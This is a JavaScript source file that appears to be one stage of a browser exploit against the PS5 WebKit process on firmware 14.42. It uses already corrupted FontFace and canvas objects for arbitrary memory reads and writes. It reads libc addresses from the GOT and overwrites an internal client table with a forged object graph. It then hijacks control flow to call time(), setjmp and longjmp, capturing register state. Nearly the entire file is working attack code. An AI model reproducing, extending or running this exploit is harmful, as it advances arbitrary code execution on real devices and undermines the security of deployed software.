// Probe v7: K1 trigger and setjmp/longjmp candidate test (PS5 14.42).
// Loaded after k1-locate-v7.js. Replaces fr_sync_cycle (captures the cycle-5
// target FontFace) and fr_scan_got (v6 scan, then k1_run_test). The
// setjmp/longjmp candidate is NOT confirmed; a wrong candidate can kill the
// WebProcess, so the last MEASURE-K1-* beacon names the step that ran.
// Before the setjmp candidate, a self-test calls libc time(buf) through the
// same callable object. time() writes to *rdi, so a non-zero qword at buf
// proves that the trigger reached the callable with rdi = bufAddr.

//#region K1 test
function k1_exec() {
  const vt = fr_vt_num();
  const cand = K1_CANDIDATES[K1_CANDIDATE_INDEX];
  if (!cand) throw new Error('K1_CANDIDATE_INDEX');
  if (!fr_cf || !fr_fake_client_vt || !fr_function_ap) throw new Error('K1_STATE');
  const stageSet = font_sets[1];
  if (!stageSet) throw new Error('K1_STAGE_SET');
  if (!k1_target_face) throw new Error('K1_TARGET_MISS');

  // 1. Candidate GOT slots (libc band), read fresh.
  fr_cache.clear();
  const sjAddr = fr_read_qword(vt + GOT_BASE_DELTA + cand.setjmpSlot, 'K1-GOT-SJ');
  const ljAddr = fr_read_qword(vt + GOT_BASE_DELTA + cand.longjmpSlot, 'K1-GOT-LJ');
  const deltaLJ = ljAddr - sjAddr;
  fr_log(
    'MEASURE-K1-GOT',
    'cand=' + cand.id +
      '|setjmpRva=0x' + cand.setjmpRva.toString(16) +
      '|setjmpSlot=0x' + cand.setjmpSlot.toString(16) +
      '|setjmp=' + hex64(sjAddr) +
      '|longjmpRva=0x' + cand.longjmpRva.toString(16) +
      '|longjmpSlot=0x' + cand.longjmpSlot.toString(16) +
      '|longjmp=' + hex64(ljAddr) +
      '|delta=' + offhex(deltaLJ) +
      '|lib=' + (fr_is_lib_ptr(sjAddr) && fr_is_lib_ptr(ljAddr) ? 1 : 0) +
      '|cycles=' + fr_stage,
  );
  if (!fr_is_lib_ptr(sjAddr) || !fr_is_lib_ptr(ljAddr) || deltaLJ !== 0x50) throw new Error('K1_GOT_PAIR');

  // 2. Stage buffer (TTF, signature, nonce), stage FontFace, target face.
  const stageRaw = new Uint8Array(K1_STAGE_SIZE);
  const fontBinary = atob(K1_STAGE_FONT_B64);
  if (fontBinary.length === 0 || fontBinary.length > K1_STAGE_SIZE) throw new Error('K1_FIXTURE_LEN_' + fontBinary.length);
  for (let i = 0; i < fontBinary.length; i++) stageRaw[i] = fontBinary.charCodeAt(i) & 255;
  if (stageRaw[0] !== 0 || stageRaw[1] !== 1 || stageRaw[2] !== 0 || stageRaw[3] !== 0) throw new Error('K1_FIXTURE');
  const stageView = new DataView(stageRaw.buffer);
  for (let i = 0; i < K1_SIGNATURE.length; i++) stageView.setUint32(K1_STAGE_K + i * 4, K1_SIGNATURE[i] >>> 0, true);
  const nonce = (((Date.now() ^ Math.floor(Math.random() * 0x7fffffff)) >>> 0) | 1) >>> 0;
  stageView.setUint32(K1_STAGE_NONCE, nonce, true);
  const stageFace = new FontFace('p1245_stage', stageRaw.buffer, { style: 'normal', weight: '400' });
  stageSet.add(stageFace);
  if (stageSet.has(stageFace) !== true) throw new Error('K1_STAGE_SET_ADD');
  const family = 'fr_' + hex32((Date.now() >>> 0) & 0xffffffff);
  fr_cache.clear();
  fr_ctx[0].setLineDash(K1_FAKE_PROPERTIES);
  k1_target_face.family = family;
  if (String(k1_target_face.family) !== family) throw new Error('K1_TARGET_FAMILY');
  stageSet.add(k1_target_face);
  if (stageSet.has(k1_target_face) !== true) throw new Error('K1_TARGET_ADD');

  // 3. Locate the stage backing through the live CF+0x58 client table.
  const stage = k1_locate_stage();
  const seenNonce = rd_u32(fr_read_memory(stage.backing + K1_STAGE_NONCE, 4, 'K1-NONCE'), 0);
  fr_log(
    'MEASURE-K1-LOCATE',
    'table=' + hex64(stage.table) +
      '|set=' + hex64(stage.set) +
      '|face=' + hex64(stage.face) +
      '|backing=' + hex64(stage.backing) +
      '|vecSize=' + stage.vecSize +
      '|nonce=' + (seenNonce === nonce ? 1 : 0) +
      '|cycles=' + fr_stage,
  );
  if (seenNonce !== nonce) throw new Error('K1_NONCE');
  if (stageSet.delete(k1_target_face) !== true || stageSet.has(k1_target_face) !== false) throw new Error('K1_TARGET_DETACH');

  // 4. Fake graph at CF+0x58 and callable object at backing+0x300.
  const backing = stage.backing;
  const callable = backing + K1_STAGE_K;
  const graphBase = backing + K1_STAGE_GRAPH;
  const graphPtr = graphBase + 0x3c;
  const apTable = fr_function_ap - 0x8180;
  const clientsOrig = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-ORIG');
  const tableOrig = rd_u64(clientsOrig, 0);
  const opOrig = rd_u32(clientsOrig, 8);
  const maxOrig = rd_u32(clientsOrig, 12);
  if (opOrig > maxOrig) throw new Error('K1_CF_COUNTS');
  let slot2 = 0;
  let sjRip = 0;
  let sjRsp = 0;
  let sjRbx = 0;
  let sjRbp = 0;
  let sjCw = 0;
  let sjMx = 0;
  let sjSrc = 'view';
  let ljReturned = 0;
  let wired = false;
  const restore = () => {
    fr_sync_write_pointer(fr_cf + 0x58, tableOrig, 'K1-CF-RESTORE');
    fr_sync_write_pair(fr_cf + 0x60, opOrig, maxOrig, 'K1-CF-RESTORE-COUNTS');
    fr_cache.clear();
    const back = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-RESTORED');
    const bt = rd_u64(back, 0);
    const bo = rd_u32(back, 8);
    const bm = rd_u32(back, 12);
    fr_log(
      'MEASURE-K1-RESTORE',
      'table=' + hex64(bt) +
        '|expect=' + hex64(tableOrig) +
        '|op=' + bo +
        '|max=' + bm +
        '|ok=' + (bt === tableOrig && bo === opOrig && bm === maxOrig ? 1 : 0) +
        '|cycles=' + fr_stage,
    );
  };

  try {
    slot2 = fr_read_qword(apTable + 0x10, 'K1-AP-SLOT2');
    const slot2Delta = slot2 - vt;
    if (!fr_is_lib_ptr(slot2) || slot2Delta !== -0x29a9078) {
      fr_log('MEASURE-K1-AP', 'apTable=' + hex64(apTable) + '|slot2=' + hex64(slot2) + '|slot2Delta=' + offhex(slot2Delta));
      throw new Error('K1_AP_SLOT2');
    }
    fr_sync_write_pointer(fr_cf + 0x58, graphPtr, 'K1-CF-CLIENTS');
    fr_sync_write_pair(fr_cf + 0x60, opOrig, maxOrig, 'K1-CF-COUNTS');
    wired = true;
    // Self-test: P45 pair write into the stage buffer, read via stage_view.
    fr_sync_write_pair(backing + K1_STAGE_GRAPH + 0x100, 0x3b, 0x123, 'K1-WTEST');
    const wtestFrom = stageView.getUint32(K1_STAGE_GRAPH + 0x100, true);
    const wtestTo = stageView.getUint32(K1_STAGE_GRAPH + 0x104, true);
    fr_cache.clear();
    const clientsNow = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-VERIFY');
    const tableNow = rd_u64(clientsNow, 0);
    const opNow = rd_u32(clientsNow, 8);
    const maxNow = rd_u32(clientsNow, 12);
    fr_log(
      'MEASURE-K1-WIRE',
      'cf=' + hex64(fr_cf) +
        '|graph=' + hex64(graphBase) +
        '|graphPtr=' + hex64(graphPtr) +
        '|origTable=' + hex64(tableOrig) +
        '|table=' + hex64(tableNow) +
        '|op=' + opNow +
        '|max=' + maxNow +
        '|origOp=' + opOrig +
        '|origMax=' + maxOrig +
        '|wtest=' + hex32(wtestFrom) + ',' + hex32(wtestTo) +
        '|cycles=' + fr_stage,
    );
    if (wtestFrom !== 0x3b || wtestTo !== 0x123) throw new Error('K1_WTEST');
    if (tableNow !== graphPtr || opNow !== opOrig || maxNow !== maxOrig) throw new Error('K1_WIRING');

    // 5. Callable self-test: call libc time(buf) (GOT+0x2018 = libc+0x64cb0)
    // through the same graph. time() writes the epoch seconds to *rdi when
    // rdi is not 0, so a non-zero qword at buf proves the callable ran with
    // rdi = bufAddr. No jmp_buf is involved.
    const bufAddr = backing + K1_JMPBUF_ORIG;
    const timeAddr = fr_read_qword(vt + GOT_BASE_DELTA + 0x2018, 'K1-GOT-TIME');
    fr_log(
      'MEASURE-K1-DIAG-GOT',
      'slot=0x2018|time=' + hex64(timeAddr) + '|lib=' + (fr_is_lib_ptr(timeAddr) ? 1 : 0) + '|cycles=' + fr_stage,
    );
    if (!fr_is_lib_ptr(timeAddr)) throw new Error('K1_TIME_GOT');
    for (let i = 0; i < 0x100; i++) stageRaw[K1_JMPBUF_ORIG + i] = 0;
    fr_ctx[0].setLineDash(K1_FAKE_PROPERTIES);
    k1_target_face.family = family;
    k1_pack_graph(stageView, backing, fr_cf + 0xa0, callable);
    k1_w64(stageView, K1_STAGE_K, apTable);
    k1_w64(stageView, K1_STAGE_K + 8, bufAddr);
    k1_w64(stageView, K1_STAGE_K + 16, timeAddr);
    k1_adjust_toggle ^= 1;
    try {
      k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
    } catch (e) {
      fr_log('MEASURE-K1-TRIGGER-ERR', 'phase=diag|' + String((e && e.message) || e).slice(0, 120));
    }
    let diagVal = k1_read_stage_qword(stageView, K1_JMPBUF_ORIG);
    let diagSrc = 'view';
    if (!(diagVal > 0x50000000 && diagVal < 0x8000000000)) {
      diagSrc = 'p45';
      fr_cache.clear();
      const db = fr_read_memory(bufAddr, 8, 'K1-DIAG-BUF');
      diagVal = rd_u64(db, 0);
    }
    fr_log(
      'MEASURE-K1-DIAG',
      'time=' + hex64(diagVal) +
        '|src=' + diagSrc +
        '|buf=' + hex64(bufAddr) +
        '|callable=' + hex64(callable) +
        '|cycles=' + fr_stage,
    );
    if (!(diagVal > 0x50000000 && diagVal < 0x8000000000)) throw new Error('K1_DIAG_NO_CALL');

    // 6. setjmp capture through the callable object.
    for (let i = 0; i < 0x200; i++) stageRaw[K1_JMPBUF_ORIG + i] = 0;
    fr_ctx[0].setLineDash(K1_FAKE_PROPERTIES);
    k1_target_face.family = family;
    k1_pack_graph(stageView, backing, fr_cf + 0xa0, callable);
    k1_w64(stageView, K1_STAGE_K, apTable);
    k1_w64(stageView, K1_STAGE_K + 8, bufAddr);
    k1_w64(stageView, K1_STAGE_K + 16, sjAddr);
    fr_log(
      'MEASURE-K1-PRE',
      'cand=' + cand.id +
        '|setjmpRva=0x' + cand.setjmpRva.toString(16) +
        '|setjmpSlot=0x' + cand.setjmpSlot.toString(16) +
        '|setjmp=' + hex64(sjAddr) +
        '|longjmp=' + hex64(ljAddr) +
        '|buf=' + hex64(bufAddr) +
        '|callable=' + hex64(callable) +
        '|apTable=' + hex64(apTable) +
        '|slot2=' + hex64(slot2) +
        '|slot2Delta=' + offhex(slot2 - vt) +
        '|cycles=' + fr_stage,
    );
    k1_adjust_toggle ^= 1;
    try {
      k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
    } catch (e) {
      fr_log('MEASURE-K1-TRIGGER-ERR', 'phase=sj|' + String((e && e.message) || e).slice(0, 120));
    }
    const readSj = () => {
      sjRip = k1_read_stage_qword(stageView, K1_JMPBUF_ORIG);
      sjRbx = k1_read_stage_qword(stageView, K1_JMPBUF_ORIG + 8);
      sjRsp = k1_read_stage_qword(stageView, K1_JMPBUF_ORIG + 0x10);
      sjRbp = k1_read_stage_qword(stageView, K1_JMPBUF_ORIG + 0x18);
      sjCw = stageView.getUint16(K1_JMPBUF_ORIG + 0x40, true);
      sjMx = stageView.getUint16(K1_JMPBUF_ORIG + 0x44, true);
    };
    readSj();
    if (!k1_sj_ok(sjRip, sjRsp, sjCw, sjMx)) {
      sjSrc = 'p45';
      fr_cache.clear();
      const raw = fr_read_memory(bufAddr, K1_JMPBUF_SIZE, 'K1-JMPBUF');
      for (let i = 0; i < K1_JMPBUF_SIZE; i++) stageRaw[K1_JMPBUF_ORIG + i] = raw[i] & 255;
      readSj();
    }
    fr_log(
      'MEASURE-K1-SJ',
      'rip=' + hex64(sjRip) +
        '|rsp=' + hex64(sjRsp) +
        '|rbx=' + hex64(sjRbx) +
        '|rbp=' + hex64(sjRbp) +
        '|cw=0x' + hex32(sjCw) +
        '|mx=0x' + hex32(sjMx) +
        '|slot2=' + hex64(slot2) +
        '|delta=' + offhex(sjRip - slot2) +
        '|src=' + sjSrc +
        '|ok=' + (k1_sj_ok(sjRip, sjRsp, sjCw, sjMx) ? 1 : 0) +
        '|cycles=' + fr_stage,
    );
    if (!k1_sj_ok(sjRip, sjRsp, sjCw, sjMx)) throw new Error('K1_SJ_CAPTURE');

    // 7. longjmp returns to the captured setjmp site.
    fr_ctx[0].setLineDash(K1_FAKE_PROPERTIES);
    k1_target_face.family = family;
    k1_pack_graph(stageView, backing, fr_cf + 0xa0, callable);
    k1_w64(stageView, K1_STAGE_K, apTable);
    k1_w64(stageView, K1_STAGE_K + 8, bufAddr);
    k1_w64(stageView, K1_STAGE_K + 16, ljAddr);
    fr_log(
      'MEASURE-K1-LJ-PRE',
      'cand=' + cand.id +
        '|longjmpRva=0x' + cand.longjmpRva.toString(16) +
        '|longjmpSlot=0x' + cand.longjmpSlot.toString(16) +
        '|longjmp=' + hex64(ljAddr) +
        '|buf=' + hex64(bufAddr) +
        '|rip=' + hex64(sjRip) +
        '|rsp=' + hex64(sjRsp) +
        '|cycles=' + fr_stage,
    );
    k1_adjust_toggle ^= 1;
    try {
      k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
      ljReturned = 1;
    } catch (e) {
      fr_log('MEASURE-K1-TRIGGER-ERR', 'phase=lj|' + String((e && e.message) || e).slice(0, 120));
    }
    fr_log(
      'MEASURE-K1-LJ-POST',
      'returned=' + ljReturned +
        '|rip=' + hex64(k1_read_stage_qword(stageView, K1_JMPBUF_ORIG)) +
        '|rsp=' + hex64(k1_read_stage_qword(stageView, K1_JMPBUF_ORIG + 0x10)) +
        '|cycles=' + fr_stage,
    );
  } finally {
    if (wired) {
      try {
        restore();
      } catch (e) {
        fr_log('MEASURE-K1-RESTORE-ERR', String((e && e.message) || e).slice(0, 120));
      }
    }
  }
  k1_result =
    'cand=' + cand.id +
    '|setjmpRva=0x' + cand.setjmpRva.toString(16) +
    '|longjmpRva=0x' + cand.longjmpRva.toString(16) +
    '|setjmpOk=1' +
    '|longjmpReturned=' + ljReturned +
    '|rip=' + hex64(sjRip) +
    '|delta=' + offhex(sjRip - slot2) +
    '|rsp=' + hex64(sjRsp) +
    '|cw=0x' + hex32(sjCw) +
    '|mx=0x' + hex32(sjMx) +
    '|cycles=' + fr_stage;
}

function k1_run_test() {
  try {
    k1_exec();
    fr_log('MEASURE-K1-RESULT', k1_result);
  } catch (e) {
    fr_log('MEASURE-K1-ABORT', String((e && e.message) || e).slice(0, 160));
    throw e;
  }
}
//#endregion

//#region overrides
// Capture the cycle-5 FontFace; keeps the v5 cycle body.
function fr_sync_cycle(d) {
  if (fr_stage + 1 > FR_MAX_CYCLES) throw new Error('FR_CYCLE_LIMIT');
  fr_stage++;
  const s = fr_stage;
  fr_plan[s] = d;
  const ur = 'U+' + d.from.toString(16).toUpperCase() + '-' + d.to.toString(16).toUpperCase();
  const face = new FontFace('FR' + s, 'local(serif)', { unicodeRange: ur });
  if (s === 5) k1_target_face = face;
  face.loaded;
  document.fonts.add(face);
  try {
    fr_ctx[s - 1].font = '10px FR' + s;
    fr_ctx[s - 1].measureText(String.fromCharCode(d.from));
  } catch (e) {
    fr_log('S' + s + '-X', e.name);
  }
  return s;
}

// Save v6 fr_scan_got and assign (not declare) fr_scan_got to avoid hoisting.
const fr_k1_v6_scan = fr_scan_got;
fr_scan_got = function () {
  fr_k1_v6_scan();
  k1_run_test();
};
//#endregion
